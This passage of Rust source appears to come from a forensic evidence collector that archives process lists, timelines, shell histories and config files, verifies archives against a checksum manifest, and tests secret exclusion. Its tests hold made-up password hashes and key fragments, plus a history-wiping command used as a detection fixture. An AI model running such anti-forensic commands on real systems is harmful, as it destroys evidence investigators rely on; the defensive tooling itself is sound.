    if ctx.root.is_real() {
        say("the running programs that aren't as a package installed them");
        a.part("the running programs that aren't as a package installed them", |a| {
            let asked: Vec<_> = programs.iter().filter(|p| p.fate.is_empty()).map(|p| (p.id, p.exe.clone(), p.md5.clone(), p.sum.clone())).collect();
            let whose = ask(ctx, move |c| whose(c, &asked))?.unwrap_or_default();
            save_programs(a, &mut programs, &mut shares, &|p| whose.get(&p.id).and_then(|w| w.clone().err()), &exe_of)?;
            let mut t = String::from("PIDS\tPROGRAM\tSIZE\tSHA256\tIN THIS ARCHIVE\n");
            for p in &programs {
                let pids: Vec<String> = p.pids.iter().take(20).map(|p| p.to_string()).collect();
                let more = if p.pids.len() > 20 { format!(" and {} more", p.pids.len() - 20) } else { String::new() };
                let fate = match whose.get(&p.id) {
                    _ if !p.fate.is_empty() => p.fate.clone(),
                    Some(Ok(own)) => format!("not copied: {own}"),
                    _ => format!("not copied: {BROKE}"),
                };
                t.push_str(&format!("{}{more}\t{}\t{}\t{}\t{}\n", pids.join(" "), shown(&p.exe), p.size, p.sum, sanitize(&fate)));
            }
            a.text("volatile/programs/programs.tsv", t.as_bytes())
        })?;
    }
    a.part("the time line and the commands worth a look", |a| {
        let t = now_epoch();
        let (from, to) = (began as i64 - 30 * 86_400, began as i64);
        if let Some(tl) = ask(ctx, move |c| super::timeline::collect(c, from, to))? {
            a.text(CSV, super::timeline::csv(&tl).as_bytes())?;
            gaps(a, &tl);
            a.step(t, "put together the time line", &format!("{} events", tl.events.len()));
        } else {
            a.miss(CSV, BROKE);
        }
        let t = now_epoch();
        let Some((cmds, notes)) = ask(ctx, |c| super::history::collect(&c.root))? else { a.miss("findings/commands-worth-a-look.tsv", BROKE); return Ok(()) };
        let mut h = String::new();
        for (p, l, w) in &notes {
            h.push_str(&format!("{}\t{p}\t{w}\n", l.label()));
        }
        for c in cmds.iter().filter(|c| !c.why.is_empty()) {
            h.push_str(&format!("{}\t{}:{}\t{}\t{}\t{}\n", c.level.label(), c.file, c.line, c.user, c.text, c.why));
        }
        a.text("findings/commands-worth-a-look.tsv", h.as_bytes())?;
        a.step(t, "compared the commands of the histories", &format!("{} commands", cmds.len()));
        Ok(())
    })?;

    if o.files {
        for (what, dir, depth, bytes) in PLACES {
            say(what);
            let want = |rel: &[u8], _: bool| {
                let some = match *dir {
                    // of the package records only the lists of files and checksums
                    "/var/lib/dpkg/info" => rel.ends_with(b".md5sums"),
                    CHANGES => o.secrets || rel.ends_with(b"manifest.json") || !rel.contains(&b'.'),
                    _ => true,
                };
                some.then_some(FILE_MAX)
            };
            a.part(dir, |a| a.tree(ctx, dir, *depth, &mut Share::of(*bytes), &want))?;
        }
        if !o.secrets && ctx.root.exists(CHANGES) {
            a.miss(CHANGES, "only the list of each change: the copies of the files it changed can hold passwords, and only `secrets on` copies them");
        }
        say("the homes' start files and histories");
        let mut homes_left = HOMES_MAX;
        for (h, most) in homes(ctx) {
            let mut share = Share::of(most.min(homes_left));
            let had = share.bytes;
            a.part(&h, |a| a.tree(ctx, &h, 8, &mut share, &of_home))?;
            homes_left -= had - share.bytes;
        }
        if ctx.root.is_real() {
            say("the installed packages");
            a.part("the installed packages", |a| {
                let t = now_epoch();
                match ask(ctx, |c| crate::sys::packages::installed(c.family))?.unwrap_or_else(|| Err(BROKE.into())) {
                    Ok(v) => {
                        a.text("state/packages.txt", v.iter().map(|(n, v)| format!("{n}\t{v}\n")).collect::<String>().as_bytes())?;
                        a.step(t, "listed the installed packages", &format!("{} packages", v.len()));
                    }
                    Err(e) => a.miss("the installed packages", e),
                }
                Ok(())
            })?;
        }
    }
    // with no room even for the lists, the last part makes room for them
    while let Err(e) = lists(a, began).and_then(|()| a.shut()) {
        a.take_back(e)?;
    }
    a.members -= 2;
    Ok(())
}

/// The time line's place in the archive.
const CSV: &str = "findings/timeline-30-days.csv";

/// What the time line doesn't have: the sources that couldn't be read, and what came before the oldest event
/// when there were too many. Whoever reads it later would take a silence for an answer.
fn gaps(a: &mut Archive, tl: &Timeline) {
    if tl.cut {
        a.miss(CSV, format!("it holds only {} events: of some kinds the oldest are left out, and the lines from the time line that follow say of which, and from when on it has them all", tl.events.len()));
    }
    for (name, why) in tl.read.iter().filter_map(|(n, r)| r.as_ref().err().map(|e| (n, e))) {
        a.miss(&format!("{CSV}, from {name}"), why);
    }
}

/// What is said where [`aside`] has no answer.
const BROKE: &str = "working it out broke off without an answer";

/// The PIDs of the table.
fn pids_of(rows: &[Row]) -> Vec<i32> {
    rows.iter().filter_map(|(l, ..)| l.split('\t').next()?.parse().ok()).collect()
}

/// The homes to copy from and the most of each, people's first; each once, and none that lies in a place
/// that is copied anyway: a file twice in the archive looks like one that was added.
fn homes(ctx: &Ctx) -> Vec<(String, u64)> {
    let copied = |h: &str| PLACES.iter().any(|(_, d, ..)| h.strip_prefix(d).is_some_and(|r| r.is_empty() || r.starts_with('/')));
    let super::Homes { all, people, domains } = super::homes_of(&ctx.root);
    // (what lies in a domain's directory itself, and at the end, with what is left, its homes)
    let (dirs, theirs): (Vec<String>, Vec<Vec<String>>) = domains.into_iter().unzip();
    let (people, mut seen) = (people + dirs.len(), BTreeSet::new());
    let each = dirs.iter().chain(&all).enumerate().map(|(i, h)| (h, if i < people { HOME_EACH } else { HOME_OF_SERVICE })).chain(theirs.iter().flatten().map(|h| (h, HOME_EACH)));
    each.map(|(h, most)| (h.trim_end_matches('/').to_string(), most)).filter(|(h, _)| !copied(h) && seen.insert(h.clone())).collect()
}

/// What the archive ends with: what isn't in it, the links, the log, and the manifest, which can't hold its own
/// checksum.
fn lists(a: &mut Archive, began: u64) -> io::Result<()> {
    let missed: String = a.missed.iter().map(|(w, why)| format!("{w}\t{why}\n")).collect();
    a.text("not-collected.tsv", missed.as_bytes())?;
    let links = a.links.clone();
    a.text("files/symbolic-links.tsv", links.as_bytes())?;
    let mut log = a.log.clone();
    log.push_str(&format!("{}  {}  finished: {} members, {}, {} not collected\n", iso_utc(began), iso_utc(now_epoch()), a.members, fmt_bytes(a.total), a.missed.len()));
    a.text("collection.log", log.as_bytes())?;
    let manifest = a.manifest.clone();
    a.text("manifest.sha256", &manifest)?;
    // the end of a tar archive
    a.put(&[0u8; 1024])
}

/// Why a program failed, as far as it says so: what it printed as its answer is no reason.
fn failure(o: &crate::util::Output) -> String {
    if o.err.trim().is_empty() {
        return format!("it ended with exit status {}", o.code);
    }
    crate::util::Output { code: o.code, out: String::new(), err: o.err.clone() }.reason()
}

/// One program's answer into the archive, with the command at its top in the log only: the member is what
/// it printed and nothing else, but for the passwords on command lines.
fn command(ctx: &Ctx, a: &mut Archive, name: &str, argv: &'static [&'static str]) -> io::Result<()> {
    let argv = if argv[0] == "ps" && !a.secrets { PS } else { argv };
    let what = argv.join(" ");
    if !ctx.have(argv[0]) {
        a.miss(&what, format!("{} isn't installed", argv[0]));
        return Ok(());
    }
    let t = now_epoch();
    let Some(o) = ask(ctx, |c| c.cmd(argv))? else { a.miss(&what, BROKE); return Ok(()) };
    let why = failure(&o);
    if o.out.trim().is_empty() && !o.ok() {
        a.step(t, &format!("ran `{what}`"), &format!("failed: {why}"));
        a.miss(&what, why);
        return Ok(());
    }
    let mask = !a.secrets && WITH_COMMAND_LINES.contains(&argv[0]);
    let out = if mask { o.out.lines().map(|l| crate::report::process::line_without_secrets(l) + "\n").collect() } else { o.out.clone() };
    a.text(name, out.as_bytes())?;
    a.step(t, &format!("ran `{what}`"), &format!("{}{}", fmt_bytes(out.len() as u64), if o.ok() { String::new() } else { format!(", but it failed: {why}") }));
    if !o.ok() {
        a.miss(&what, format!("its answer may be incomplete: {why}"));
    }
    if o.out.len() >= OUTPUT_MAX {
        a.miss(&what, format!("only the first {} of its answer", fmt_bytes(OUTPUT_MAX as u64)));
    }
    Ok(())
}

// ------------------------------------------------------------------------------- checking one

/// What checking an archive found.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Checked {
    /// Members whose checksum is the manifest's.
    pub good: usize,
    /// Members that differ, or that the manifest doesn't name.
    pub bad: Vec<(String, String)>,
    /// In the manifest, but not in the archive.
    pub missing: Vec<String>,
    /// The archive's own SHA-256, and whether the file beside it agrees (None: there is none).
    pub sha256: String,
    pub beside: Option<bool>,
    /// The case file's text.
    pub case: String,
}

impl Checked {
    /// Whether everything is as it was collected.
    pub fn whole(&self) -> bool {
        self.good > 0 && self.bad.is_empty() && self.missing.is_empty() && self.beside != Some(false)
    }
}

/// Check the archive at `path` against its own manifest and the checksum beside it.
pub fn verify(path: &str) -> Result<Checked, String> {
    let p = Path::new(path);
    let e = |e: io::Error| format!("{path}: {}", plain_io(&e.to_string()));
    let sums = hash::sums_of(&mut hash::open_quietly(p).map_err(e)?, u64::MAX, [false, false, true], |_| Ok(())).map_err(e)?;
    let mut c = Checked { sha256: sums.sha256, ..Default::default() };
    // an empty one is what is left where writing it failed: it says nothing about the archive
    c.beside = crate::fsys::read_file(Path::new(&format!("{path}.sha256"))).ok().and_then(|t| String::from_utf8_lossy(&t).split_whitespace().next().map(|w| w == c.sha256));
    let mut file = hash::open_quietly(p).map_err(e)?;
    let mut magic = [0u8; 2];
    file.read_exact(&mut magic).map_err(e)?;
    let file = hash::open_quietly(p).map_err(e)?;
    let mut child = None;
    let mut r: Box<dyn Read> = if magic == [0x1f, 0x8b] {
        let mut g = Command::new(crate::util::bin_path("gzip")).args(["-dc"]).stdin(Stdio::from(file)).stdout(Stdio::piped()).stderr(Stdio::null()).spawn().map_err(|e| format!("gzip: {e}"))?;
        let out = g.stdout.take().ok_or("gzip has no output")?;
        child = Some(g);
        Box::new(io::BufReader::new(out))
    } else {
        Box::new(io::BufReader::new(file))
    };
    let read = members(&mut r);
    drop(r);
    if let Some(mut g) = child {
        let _ = g.wait();
    }
    let (found, manifest, case) = read.map_err(|e| format!("{path} can't be read to its end: {}", plain_io(&e.to_string())))?;
    let mut want: BTreeMap<Vec<u8>, String> = BTreeMap::new();
    for l in manifest.split(|b| *b == b'\n').filter(|l| !l.is_empty()) {
        match manifest_entry(l) {
            None => c.bad.push(("manifest.sha256".into(), format!("a line of it can't be read: {}", crate::util::ellipsize(&shown(l), 200)))),
            Some((name, _)) if want.contains_key(&name) => c.bad.push((shown(&name), "the manifest names it twice".into())),
            Some((name, sum)) => drop(want.insert(name, sum)),
        }
    }
    if want.is_empty() {
        return Err(format!("{path} has no manifest.sha256: it isn't an archive made here, or its end is missing"));
    }
    let mut seen: BTreeSet<&[u8]> = BTreeSet::new();
    for (n, h) in &found {
        if !seen.insert(n) {
            c.bad.push((shown(n), "it is in the archive twice: unpacking keeps the last one".into()));
            continue;
        }
        if n == b"manifest.sha256" {
            continue;
        }
        match want.get(n) {
            Some(w) if w == h => c.good += 1,
            Some(_) => c.bad.push((shown(n), "its content isn't what was collected".into())),
            None => c.bad.push((shown(n), "the manifest doesn't name it: it was added later".into())),
        }
    }
    c.missing = want.keys().filter(|n| !seen.contains(n.as_slice())).map(|n| shown(n)).collect();
    c.case = case;
    Ok(c)
}

/// The most of an extended header that is read: names and numbers, which the archives made here keep far below.
const HEADER_MAX: u64 = MIB;
/// The most kept in memory of an archive's names, and of its manifest: ten times what the places can give.
const NAMES_MAX: usize = 256 << 20;

/// The members of a tar stream: (name without the top directory, SHA-256) of every file, the manifest
/// and the case's text. The archive can come from anywhere, so nothing in it decides how much memory this takes.
fn members(r: &mut dyn Read) -> io::Result<(Vec<(Vec<u8>, String)>, Vec<u8>, String)> {
    let damaged = || io::Error::other("a member's header is damaged");
    let mut out: Vec<(Vec<u8>, String)> = Vec::new();
    let (mut manifest, mut case, mut held) = (Vec::new(), String::new(), 0);
    let (mut long, mut big): (Option<Vec<u8>>, Option<u64>) = (None, None);
    loop {
        let mut h = [0u8; 512];
        r.read_exact(&mut h)?;
        if h.iter().all(|b| *b == 0) {
            return Ok((out, manifest, case));
        }
        let text = |a: usize, n: usize| { let b = &h[a..a + n]; &b[..b.iter().position(|c| *c == 0).unwrap_or(n)] };
        let number = |a: usize, n: usize| std::str::from_utf8(text(a, n)).ok().and_then(|t| u64::from_str_radix(t.trim(), 8).ok());
        let sum: u64 = h.iter().enumerate().map(|(i, b)| if (148..156).contains(&i) { 32 } else { u64::from(*b) }).sum();
        if number(148, 8) != Some(sum) {
            return Err(damaged());
        }
        let kind = h[156];
        let size = if kind == b'x' { None } else { big.take() }.or_else(|| number(124, 12)).unwrap_or(0);
        if matches!(kind, b'x' | b'L') && size > HEADER_MAX {
            return Err(damaged());
        }
        let mut body = r.take(size);
        if kind == b'x' {
            let mut b = Vec::new();
            body.read_to_end(&mut b)?;
            let mut at = 0;
            while let Some(sp) = b[at..].iter().position(|c| *c == b' ') {
                let Some(n) = std::str::from_utf8(&b[at..at + sp]).ok().and_then(|n| n.parse::<usize>().ok()).filter(|n| *n > sp + 1 && at.checked_add(*n).is_some_and(|e| e <= b.len())) else { break };
                let rec = &b[at + sp + 1..at + n - 1];
                if let Some(p) = rec.strip_prefix(b"path=") {
                    long = Some(p.to_vec());
                }
                if let Some(s) = rec.strip_prefix(b"size=") {
                    big = std::str::from_utf8(s).ok().and_then(|s| s.parse().ok());
                }
                at += n;
            }
        } else if kind == b'L' {
            // GNU tar's own way to write a long name: an archive that was unpacked and packed again
            let mut b = Vec::new();
            body.read_to_end(&mut b)?;
            b.truncate(b.iter().position(|c| *c == 0).unwrap_or(b.len()));
            long = Some(b);
        } else {
            let full = long.take().unwrap_or_else(|| if &h[257..263] == b"ustar\0" && h[345] != 0 { [text(345, 155), b"/", text(0, 100)].concat() } else { text(0, 100).to_vec() });
            let mut full = &full[..];
            while let Some(rest) = full.strip_prefix(b"./") {
                full = rest;
            }
            let name = full.iter().position(|b| *b == b'/').map_or(full, |i| &full[i + 1..]).to_vec();
            let many = |held: usize| if held > NAMES_MAX { Err(io::Error::other("it has more members than any archive made here")) } else { Ok(()) };
            held += name.len() + 100;
            many(held)?;
            let mut kept = Vec::new();
            let want = matches!(&name[..], b"manifest.sha256" | b"case.txt");
            let s = hash::sums_of(&mut body, u64::MAX, [false, false, true], |b| {
                if want {
                    held += b.len();
                    kept.extend_from_slice(b);
                }
                many(held)
            })?;
            if s.bytes != size {
                return Err(io::Error::from(io::ErrorKind::UnexpectedEof));
            }
            if name == b"manifest.sha256" {
                manifest = kept;
            } else if name == b"case.txt" {
                case = String::from_utf8_lossy(&kept).into_owned();
            }
            match kind {
                b'0' | 0 | b'7' => out.push((name, s.sha256)),
                // a directory, or a header for all that follows
                b'5' | b'g' => {}
                // a link or a device: a collection holds none (an empty checksum fits no manifest)
                _ => out.push((name, String::new())),
            }
        }
        let mut pad = vec![0u8; ((512 - size % 512) % 512) as usize];
        r.read_exact(&mut pad)?;
    }
}

/// The archives in `dir`, newest first: (path, size, when); or why the directory can't be read. The one
/// they go to by default is made with the first.
pub fn archives(ctx: &Ctx, dir: &str) -> Result<Vec<(String, u64, i64)>, String> {
    if let Err(e) = std::fs::read_dir(ctx.root.p(dir)) {
        return if dir == DIR && e.kind() == io::ErrorKind::NotFound { Ok(Vec::new()) } else { Err(plain_io(&crate::util::unreadable(&sanitize(dir), &e))) };
    }
    let mut v: Vec<(String, u64, i64)> = ctx.root.list(dir).into_iter().filter(|n| n.starts_with("evidence-") && (n.ends_with(".tar.gz") || n.ends_with(".tar"))).filter_map(|n| { let p = format!("{dir}/{n}"); std::fs::metadata(ctx.root.p(&p)).ok().map(|m| (p, m.len(), m.mtime())) }).collect();
    v.sort_by_key(|(_, _, t)| std::cmp::Reverse(*t));
    Ok(v)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::ffi::OsStrExt;

    use crate::distro::Family;
    use crate::fsys::Root;

    thread_local! {
        /// What [`room`] says on this thread, where a test decides it.
        pub(super) static ROOM_LEFT: std::cell::Cell<Option<u64>> = const { std::cell::Cell::new(None) };
    }

    #[test]
    fn pax_records_count_themselves() {
        assert_eq!(pax("path", b"a"), b"9 path=a\n");
        for n in [1, 85, 86, 87, 88, 89, 90, 900, 988, 989, 990, 991, 992] {
            let r = pax("path", &vec![b'x'; n]);
            let len: usize = std::str::from_utf8(&r).unwrap().split(' ').next().unwrap().parse().unwrap();
            assert_eq!(len, r.len(), "{n}");
        }
    }

    /// The root of a test, with everything below it gone at its end.
    struct Tree(Root);

    impl Tree {
        fn new(tag: &str) -> Tree {
            let root = Root(std::env::temp_dir().join(format!("ctrlpanel-evidence-{tag}-{}", std::process::id())));
            let _ = std::fs::remove_dir_all(&root.0);
            std::fs::create_dir_all(root.p("/out")).unwrap();
            Tree(root)
        }

        /// A file, under a name that needn't be text.
        fn put(&self, p: impl AsRef<[u8]>, b: impl AsRef<[u8]>) {
            let p = self.0.0.join(std::ffi::OsStr::from_bytes(p.as_ref().strip_prefix(b"/").unwrap()));
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, b).unwrap();
        }

        /// One that is `size` bytes long and takes no room.
        fn sparse(&self, p: &str, size: u64) {
            self.put(p, "");
            OpenOptions::new().write(true).open(self.0.p(p)).unwrap().set_len(size).unwrap();
        }

        fn link(&self, to: &str, p: &str) {
            std::fs::create_dir_all(self.0.p(p).parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(to, self.0.p(p)).unwrap();
        }

        /// Collect into `dir`: the archive has to be whole. What came of it, and the directory it unpacks to.
        fn collect(&self, dir: &str, secrets: bool) -> (Done, PathBuf) {
            let ctx = Ctx::fake(self.0.clone(), Family::Debian, &[]);
            // the one before it could have the same name: they have the time in seconds
            for n in self.0.list(dir).iter().filter(|n| n.starts_with("evidence-") && !n.contains("web01")) {
                std::fs::remove_file(self.0.p(&format!("{dir}/{n}"))).unwrap();
            }
            let d = collect(&ctx, &Order { dir: dir.into(), files: true, secrets, ..Order::default() }, &|_| {}).unwrap();
            let real = self.0.p(&d.archive);
            let c = verify(&real.to_string_lossy()).unwrap();
            assert!(c.whole() && c.beside == Some(true) && c.sha256 == d.sha256, "{c:?}");
            let top = self.unpack(&real);
            (d, top)
        }

        /// An archive made by hand, for one step of the collection.
        fn archive(&self) -> Archive {
            let file = OpenOptions::new().append(true).create_new(true).open(self.0.p("/out/evidence-x.tar.gz")).unwrap();
            Archive::new(file, true, File::open(self.0.p("/out")).unwrap(), &Order { dir: "/out".into(), ..Order::default() }, "evidence-x".into())
        }

        /// End it, and unpack it.
        fn end(&self, mut a: Archive) -> PathBuf {
            lists(&mut a, 0).and_then(|()| a.shut()).unwrap();
            self.unpack(&self.0.p("/out/evidence-x.tar.gz"))
        }

        /// What tar makes of an archive.
        fn unpack(&self, archive: &Path) -> PathBuf {
            let x = self.0.p(&format!("/unpacked/{}", now_epoch() as usize + self.0.list("/unpacked").len()));
            std::fs::create_dir_all(&x).unwrap();
            assert!(Command::new("tar").arg("-xzf").arg(archive).arg("-C").arg(&x).status().unwrap().success(), "tar reads it");
            std::fs::read_dir(&x).unwrap().next().unwrap().unwrap().path()
        }
    }

    impl Drop for Tree {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0.0);
        }
    }

    /// What `missed` says of `what`.
    fn why<'a>(missed: &'a [(String, String)], what: &str) -> Vec<&'a str> {
        missed.iter().filter(|(w, _)| w == what).map(|(_, y)| y.as_str()).collect()
    }

    /// A hash of the length that $6$ has, and a key of WireGuard's.
    const HASH: &str = "$6$rounds=4096$salt$GEHEIMaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const WIREGUARD: &str = "GEHEIMaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=";
    /// A line as keys have them, made up; and the start of a key in base64 once more.
    const BODY: &str = "MIIEmadeupGEHEIM0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJK/";
    const ENCODED: &str = "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFR0VIRUlN";
    const KEY: &str = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n";

    #[test]
    fn an_archive_is_collected_checked_and_a_change_is_noticed() {
        let t = Tree::new("whole");
        let root = &t.0;
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        t.put("/etc/shadow", "root:$y$secret:1::::::\n");
        t.put("/etc/ssh/ssh_host_ed25519_key", "PRIVATE");
        let deep = format!("/etc/{}/{}", "d".repeat(80), "ü".repeat(40));
        t.put(&deep, "long name");
        t.put("/var/log/auth.log", vec![b'l'; 5000]);
        t.put("/root/.bash_history", "history -c\n");
        t.link("/etc/passwd", "/etc/link");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let o = Order { dir: "/out".into(), case: "IR-7".into(), examiner: "al".into(), note: "x\u{1b}[31m".into(), files: true, secrets: false };
        let d = collect(&ctx, &o, &|_| {}).unwrap();
        let real = root.p(&d.archive).to_string_lossy().into_owned();
        let c = verify(&real).unwrap();
        assert!(c.whole() && c.beside == Some(true) && c.sha256 == d.sha256 && c.good == d.members + 1, "{c:?}");
        assert!(c.case.contains("IR-7") && !c.case.contains('\u{1b}'));
        // what tar itself makes of it
        let list = Command::new("tar").args(["-tzf", &real]).output().unwrap();
        let names = String::from_utf8_lossy(&list.stdout).into_owned();
        assert!(list.status.success() && names.contains("files/etc/passwd") && names.contains("files/var/log/auth.log") && names.contains("files/root/.bash_history") && names.contains("collection.log"), "{names}");
        assert!(!names.contains("shadow") && !names.contains("ssh_host_ed25519_key"), "{names}");
        let top = t.unpack(Path::new(&real));
        let x = top.parent().unwrap().to_path_buf();
        assert!(Command::new("sha256sum").args(["-c", "--quiet", "manifest.sha256"]).current_dir(&top).status().unwrap().success(), "sha256sum reads the manifest");
        assert_eq!(std::fs::read(top.join(format!("files{deep}"))).unwrap(), b"long name");
        assert_eq!(std::fs::read_to_string(top.join("files/symbolic-links.tsv")).unwrap(), "/etc/link\t/etc/passwd\n");
        assert!(std::fs::read_to_string(top.join("findings/commands-worth-a-look.tsv")).unwrap().contains("history -c"));
        // somebody unpacks it, changes a log, adds a file, takes one away, and packs it again
        std::fs::write(top.join("files/var/log/auth.log"), vec![b'L'; 5000]).unwrap();
        std::fs::write(top.join("files/new"), b"x").unwrap();
        std::fs::remove_file(top.join("files/etc/passwd")).unwrap();
        let forged = root.p("/forged.tar.gz");
        assert!(Command::new("tar").args(["--format=pax", "-czf"]).arg(&forged).arg("-C").arg(&x).arg(top.file_name().unwrap()).status().unwrap().success());
        let c = verify(&forged.to_string_lossy()).unwrap();
        assert!(!c.whole() && c.bad.len() == 2 && c.missing == ["files/etc/passwd"], "{c:?}");
        // packed by another tar, which writes the names its own way; with a link, and a file twice
        std::os::unix::fs::symlink("/etc/shadow", top.join("files/link")).unwrap();
        assert!(Command::new("tar").args(["--format=gnu", "-cf"]).arg(root.p("/gnu.tar")).arg("-C").arg(&x).arg(".").status().unwrap().success());
        assert!(Command::new("tar").args(["--format=gnu", "-rf"]).arg(root.p("/gnu.tar")).arg("-C").arg(&x).arg(format!("./{}/case.txt", top.file_name().unwrap().to_string_lossy())).status().unwrap().success());
        let c = verify(&root.p("/gnu.tar").to_string_lossy()).unwrap();
        let mut names: Vec<&str> = c.bad.iter().map(|b| b.0.as_str()).collect();
        names.sort_unstable();
        assert_eq!((names, c.missing.len()), (vec!["case.txt", "files/link", "files/new", "files/var/log/auth.log"], 1), "{c:?}");
        // cut off, or something else
        let b = std::fs::read(&real).unwrap();
        std::fs::write(&forged, &b[..b.len() / 2]).unwrap();
        assert!(verify(&forged.to_string_lossy()).is_err());
        std::fs::write(&forged, b"no archive").unwrap();
        assert!(verify(&forged.to_string_lossy()).is_err());
        assert_eq!(archives(&ctx, "/out").unwrap().len(), 1);
        // the directory they go to by default isn't there before the first; another one that isn't there,
        // or that is no directory, is an error and no "none"
        assert_eq!(archives(&ctx, DIR), Ok(Vec::new()));
        assert!(archives(&ctx, "/nodir").unwrap_err().contains("/nodir can't be read: No such file") && archives(&ctx, "/etc/passwd").is_err());
        for (dir, why) in [("/nowhere", "isn't a directory"), ("out", "whole path")] {
            assert!(collect(&ctx, &Order { dir: dir.into(), ..o.clone() }, &|_| {}).unwrap_err().contains(why));
        }
    }

    /// Whoever owns a home chooses what ~/.ssh, ~/.config or a directory below them is: a link there isn't
    /// followed, one level higher as little, and is written down. A link that root made is.
    #[test]
    fn a_link_in_place_of_a_directory_leads_nowhere() {
        let t = Tree::new("links");
        t.put("/etc/shadow", "root:$y$hash:1::::::\n");
        t.put("/etc/app/token", "geheim");
        t.put("/var/lib/systemd/credential.secret", "geheim");
        t.link("/etc", "/home/bo/.ssh");
        t.link("/var/lib", "/home/al/.config");
        t.link("../../../../etc/app", "/home/cy/.config/systemd/user");
        t.put("/home/cy/.config/autostart/x.desktop", "x");
        t.put("/home/dd/.ssh/authorized_keys", "ssh-ed25519 AAAA");
        // a disk of its own for the logs
        t.put("/data/log/auth.log", "x");
        t.link("data/log", "/var/log");
        std::fs::rename(t.0.p("/var/log"), t.0.p("/var/log2")).unwrap();
        t.link("../data/log", "/var/log");
        let (_, top) = t.collect("/out", false);
        let links = std::fs::read_to_string(top.join("files/symbolic-links.tsv")).unwrap();
        for l in ["/home/bo/.ssh\t/etc\n", "/home/al/.config\t/var/lib\n", "/home/cy/.config/systemd/user\t../../../../etc/app\n"] {
            assert!(links.contains(l), "{l}: {links}");
        }
        for (p, there) in [("home/bo", false), ("home/al", false), ("home/cy/.config/systemd", false), ("home/cy/.config/autostart/x.desktop", true), ("home/dd/.ssh/authorized_keys", true), ("var/log/auth.log", true), ("etc/app/token", true)] {
            assert_eq!(top.join("files").join(p).exists(), there, "{p}");
        }
    }

    /// A directory that is swapped for a link after it was seen: the way to it is walked again, name by name,
    /// and ends there.
    #[test]
    fn a_directory_swapped_for_a_link_leads_nowhere() {
        let t = Tree::new("swap");
        t.put("/etc/shadow", "x");
        t.put("/tmp/a/b/file", "x");
        let top = t.0.open_dir("/tmp").unwrap();
        let (n, stopped) = names(&reach(&top, b"a/b").unwrap(), 10).unwrap();
        assert_eq!((n, stopped), (vec![CString::new("file").unwrap()], None));
        for (gone, to) in [("/tmp/a/b", "/etc"), ("/tmp/a", "/")] {
            std::fs::rename(t.0.p(gone), t.0.p("/moved")).unwrap();
            t.link(&t.0.p(to).to_string_lossy(), gone);
            assert!(reach(&top, b"a/b").is_err() && reach(&top, b"a/etc").is_err(), "{gone}");
            std::fs::remove_file(t.0.p(gone)).unwrap();
            std::fs::rename(t.0.p("/moved"), t.0.p(gone)).unwrap();
        }
        assert!(reach(&top, b"a/b").is_ok());
    }

    /// Password files and private keys stay out by their names and by what is in them, and each is listed,
    /// with its checksum where only its content says so; what is only named like one isn't kept out where
    /// anybody can choose the name, and neither is what only mentions a key or a hash.
    #[test]
    fn secrets_stay_out_and_are_listed() {
        let t = Tree::new("secrets");
        let cert = "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n";
        let share = crate::sys::shares::cred_file("/mnt/team");
        let by_name = [
            (share.as_str(), "username=al\npassword=geheim\n"),
            ("/etc/smbcredentials", "# the file server\nusername = al\npassword = geheim\ndomain = X\n"),
            ("/etc/exim4/passwd.client", "mail.example:al:geheim\n"),
            ("/root/.google_authenticator", "GEHEIM\n\" TOTP_AUTH\n12345678\n"),
            ("/var/log/installer/autoinstall-user-data", &format!("  password: {HASH}\n")),
            ("/etc/openvpn/ta.key", "-----BEGIN OpenVPN Static key V1-----\n6acef03f62675b4b1bbd03e53b187727\n"),
            ("/etc/openvpn/tb.key", "#\n# 2048 bit OpenVPN static key\n#\n-----BEGIN OpenVPN Static key V1-----\n6acef03f62675b4b1bbd03e53b187727\n"),
        ];
        // a made-up key, each line of it between these two
        let lines = |before: &str, behind: &str| ["-----BEGIN RSA PRIVATE KEY-----", BODY, BODY, "-----END RSA PRIVATE KEY-----"].iter().map(|l| format!("{before}{l}{behind}\n")).collect::<String>();
        let by_content = [
            ("/etc/cloud/cloud.cfg.d/99-installer.cfg", format!("users:\n- name: al\n  passwd: {HASH}\n")),
            ("/etc/cloud/a.cfg", format!("  hashed_passwd: \"{HASH}\"\n")),
            ("/etc/cloud/b.cfg", "password: '$y$j9T$salt$GEHEIMaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'\n".into()),
            ("/etc/cloud/c.cfg", format!("chpasswd: 'al:{HASH}, bo:x'\n")),
            ("/etc/app/argon", "admin=$argon2id$v=19$m=65536,t=3,p=4$c2FsdHNhbHQ$GEHEIMaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n".into()),
            ("/etc/app/bcrypt", "al:$2b$10$GEHEIMaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n".into()),
            ("/etc/haproxy/bigchain.pem", format!("{}{KEY}", cert.repeat(400))),
            ("/etc/haproxy/odd.pem", format!("{cert}-----BEGIN PRIVATE KEY-----\n(not a key)\n-----END PRIVATE KEY-----\n{cert}")),
            ("/etc/haproxy/pgp", "-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: GnuPG v2\n\nlQOY\n".into()),
            ("/etc/openvpn/client.conf", "remote h\n<tls-crypt>\n-----BEGIN OpenVPN Static key V1-----\n6acef03f62675b4b1bbd03e53b187727\n</tls-crypt>\n".into()),
            ("/etc/systemd/network/wg0.netdev", format!("[WireGuard]\nPrivateKey={WIREGUARD}\n")),
            ("/etc/systemd/network/wg1.netdev", format!("[WireGuardPeer]\nPresharedKey = {WIREGUARD}\n")),
            ("/etc/netplan/50-wg.yaml", format!("      mode: wireguard\n      key: {WIREGUARD}\n")),
